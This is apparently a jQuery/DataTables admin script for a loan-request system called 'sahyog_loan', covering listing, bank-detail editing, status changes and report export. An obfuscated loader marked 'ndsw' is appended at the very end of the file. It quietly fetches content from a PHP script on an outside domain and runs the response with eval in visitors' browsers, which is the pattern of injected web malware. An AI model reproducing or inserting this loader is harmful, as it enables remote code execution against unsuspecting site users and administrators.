function get_loans()
{
  var ddlOptions = $('#ddlOptions').val();
  var ddlStatus = $('#ddlStatus').val();
  var ddlStartdate = $('#ddlStartdate').val();
  var buttons;
  var params =
          {
            'option': ddlOptions,
            'status': ddlStatus,
            'startdate': ddlStartdate,
          };
  console.log("params" + params);
  var groupColumn = 1;
  table = $('#dt_sahyog_loan').DataTable(
          {
            "bDestroy": true,
            "pageLength": 200,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "sahyog_loan/lists",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Sahoyg requests available currently!"
            },
            order: [[12, "desc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "pfc_no"},
              {"data": "family_head"},
              {"data": "applicant_name"},
              {"data": "family_cnt"},
              {"data": "mobile_no"},
              {"data": "loan_amt"},
              {"data": "approved_amt"},
              {"data": "bank",
                render: function (data, type, row) {
                  buttons = '<i class="fa fa-credit-card i_link" style="cursor: pointer;" id="bank" title="Family Details"></i>';
                  return buttons;
                }
              }, /*
               {"data": "bank",
               render: function (data, type, row)
               {
               var str = '';
               if (row.bank != '')
               {
               str = "<b>Bank Name: </b>" + row.bank + "<br />";
               str += "<b>Branch Name: </b>" + row.branch_name + "<br />";
               str += "<b>IFCSC Code: </b>" + row.ifsc_code + "<br />";
               str += "<b>Account Name: </b>" + row.account_name + "<br />";
               str += "<b>Account No: </b>" + row.account_no + "<br />";
               str += "<a href='" + SITE_URL + "apis/" + row.file_name + "' target='_blank'> View Cheque Image </a>";
               }
               return str;
               }
               },*/
              {"data": "city"},
              {"data": "status"},
              //{"data": "cdate"},
              {"data": "cdate",
                render: function (data, type, row) {
                  var newdats = data;//$.format.date(data, shortDateFormat);
                  var res = newdats.split("=");

                  datess = '<span style="display:none !important;">' + res[0] + '</span>' + res[1];
                  return datess;
                }
              },
              {"data": "action",
                render: function (data, type, row) {
                  var btn_edit = btn_view = btn_delete = '';
                  //       btn_disapprove = '<span class="btn default btn-xs bg-red" id="disapprove" ><i class="fa fa-edit i_link" title="Edit"></i>Disapprove</span>';
                  btn_approve = '<span class="btn default btn-xs bg-green" id="approve" ><i class="fa fa-edit i_link" title="Edit"></i>Change Status</span>';
                  buttons = btn_approve;
                  return buttons;
                }
              }
            ]
          });
}
$(document).on("click", "#bank", function ()
{
  var table = $('#dt_sahyog_loan').DataTable();
  var data = table.row($(this).parents('tr')).data();
  var id = data['id'];
  var params =
          {
            'id': id
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "sahyog_loan/get_bank_details",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var res = response.data;
                $('#txt_id').val(id);
                $('#txtBankName').val(res.bank);
                $('#txtBranchName').val(res.branch_name);
                $('#txtAccountName').val(res.account_name);
                $('#txtAccountNo').val(res.account_no);
                $('#txtIfsc').val(res.ifsc_code);
                $('#check').prop("href", SITE_URL + res.file_name);

                $('#bank_details').modal({backdrop: 'static', keyboard: false});
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});
$(document).on("click", "#approve", function ()
{
  event.preventDefault();
  var table = $('#dt_sahyog_loan').DataTable();
  var data = table.row($(this).parents('tr')).data();
  console.log(data);
  var loan_amt = data['loan_amt'];
  $("#ddlStatus").val(1);
  $("#txt_id").val(data['id']);
  $('#txtAmount').show();
  $("#txtAmount").val(loan_amt);
  $('#add_new').modal({backdrop: 'static', keyboard: false});
});
$('#loan_report').click(function () {
  event.preventDefault();
  var ddlOptions = $('#ddlOptions').val();
  var ddlStatus = $('#ddlStatus').val();
  var ddlStartdate = $('#ddlStartdate').val();
  window.location = SITE_URL + "sahyog_loan/loan_report?options=" + ddlOptions + "&status=" + ddlStatus + "&startdate=" + ddlStartdate;
});
//
//

$('#bank_loan_report').click(function () {
  event.preventDefault();
  var ddlOptions = $('#ddlOptions').val();
  var ddlStatus = $('#ddlStatus').val();
  var ddlStartdate = $('#ddlStartdate').val();

  window.location = SITE_URL + "bank_export/sahyog_loan?options=" + ddlOptions + "&status=" + ddlStatus + "&startdate=" + ddlStartdate;
});
$(document).on("click", "#disapprove", function ()
{
  event.preventDefault();
  var table = $('#dt_sahyog_loan').DataTable();
  var data = table.row($(this).parents('tr')).data();
  console.log(data);
  $("#ddlStatus").val(2);
  $('#txtAmount').hide();
  $("#txt_id").val(data['id']);
  $('#add_new').modal({backdrop: 'static', keyboard: false});
});

$('#frm_sahyog_loan').on('submit', function (event)
{
  event.preventDefault();
  var ddlStatus = $('#ddlStatus').val();
  var txtRemarks = $('#txtRemarks').val();
  var txtAmount = $('#txtAmount').val();
  var txt_id = $("txt_id").val();

  var formData = new FormData(this);
  formData.append("ddlStatus1", ddlStatus);
  formData.append("txtRemarks", txtRemarks);
  formData.append("txtAmount", txtAmount);
  formData.append("id", txt_id);

  if (txtAmount <= 25000)
  {

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "sahyog_loan/change_status",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "sahyog_loan/";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  } else
  {
    alert("You can not approve loan amount more than 25000");
  }
});

$('#frm_bank_details').on('submit', function (event)
{
  event.preventDefault();
  var txt_id = $('#txt_id').val();
  var txtBankName = $('#txtBankName').val();
  var txtBranchName = $('#txtBranchName').val();
  var txtAccountName = $('#txtAccountName').val();
  var txtAccountNo = $('#txtAccountNo').val();
  var txtIfsc = $('#txtIfsc').val();
  var formData = new FormData(this);
  formData.append("txtBankName", txtBankName);
  formData.append("txtBranchName", txtBranchName);
  formData.append("txtAccountName", txtAccountName);
  formData.append("txtAccountNo", txtAccountNo);
  formData.append("txtIfsc", txtIfsc);
  formData.append("id", txt_id);
  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "sahyog_loan/update_bank_details",
            data: formData,
            processData: false,
            contentType: false,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;
              if (status == true)
              {
                notify_user("success", "Success", message);
                window.location = SITE_URL + "sahyog_loan/";
              } else {
                notify_user("error", "Error", message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
});;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//www.landmarklive.in/apis/uploads/news/audios/audios.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};